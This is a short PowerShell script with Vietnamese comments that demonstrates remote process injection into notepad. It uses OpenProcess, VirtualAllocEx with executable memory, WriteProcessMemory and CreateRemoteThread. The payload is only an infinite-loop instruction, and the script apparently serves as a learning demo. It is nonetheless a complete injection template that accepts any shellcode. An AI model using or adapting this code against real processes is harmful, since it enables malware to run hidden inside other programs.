# 1. Khai bao API thong qua P/Invoke
$code = @"
using System;
using System.Runtime.InteropServices;
public class Kernel32 {
    [DllImport("kernel32.dll", SetLastError = true)] public static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, int dwProcessId);
    [DllImport("kernel32.dll", SetLastError = true)] public static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);
    [DllImport("kernel32.dll", SetLastError = true)] public static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, uint nSize, out IntPtr lpNumberOfBytesWritten);
    [DllImport("kernel32.dll", SetLastError = true)] public static extern IntPtr CreateRemoteThread(IntPtr hProcess, IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, out IntPtr lpThreadId);
}
"@

if (-not ([System.Management.Automation.PSTypeName]'Kernel32').Type) {
    Add-Type -TypeDefinition $code -Language CSharp
}

# 2. Setup Tien trinh dich: Ep kieu [int] de tranh loi Object[]
$proc = Get-Process notepad -ErrorAction SilentlyContinue | Select-Object -First 1
if ($null -eq $proc) {
    Start-Process notepad
    Start-Sleep -Seconds 2
    $proc = Get-Process notepad | Select-Object -First 1
}

[int]$procId = $proc.Id
Write-Host "Dang thuc thi tren PID: $procId" -ForegroundColor Cyan

# 3. Mo tien trinh voi quyen truy cap cao nhat
$handle = [Kernel32]::OpenProcess(0x1F0FFF, $false, $procId)

if ($handle -eq [IntPtr]::Zero) {
    Write-Host "LOI: Khong the mo tien trinh (Access Denied). Vui long chay PowerShell voi quyen Admin!" -ForegroundColor Red
    return
}

# 4. Payload: Vong lap vo tan (Assembly: JMP $)
$payloadBytes = [byte[]](0xEB, 0xFE) 
$remoteMem = [Kernel32]::VirtualAllocEx($handle, [IntPtr]::Zero, $payloadBytes.Length, 0x3000, 0x40)

# 5. Injection
$bytesWritten = [IntPtr]::Zero
$success = [Kernel32]::WriteProcessMemory($handle, $remoteMem, $payloadBytes, $payloadBytes.Length, [ref]$bytesWritten)

if ($success) {
    $threadId = [IntPtr]::Zero
    $threadHandle = [Kernel32]::CreateRemoteThread($handle, [IntPtr]::Zero, 0, $remoteMem, [IntPtr]::Zero, 0, [ref]$threadId)
    
    if ($threadHandle -ne [IntPtr]::Zero) {
        Write-Host "Injection thanh cong!" -ForegroundColor Green
        Write-Host "Thread ID: $threadId dang chay vong lap vo tan tai dia chi: $remoteMem" -ForegroundColor Cyan
        Write-Host "Kiem tra Process Explorer -> Properties -> Threads de thay luong nay."
    }
} else {
    Write-Host "Loi khi ghi bo nho!" -ForegroundColor Red
}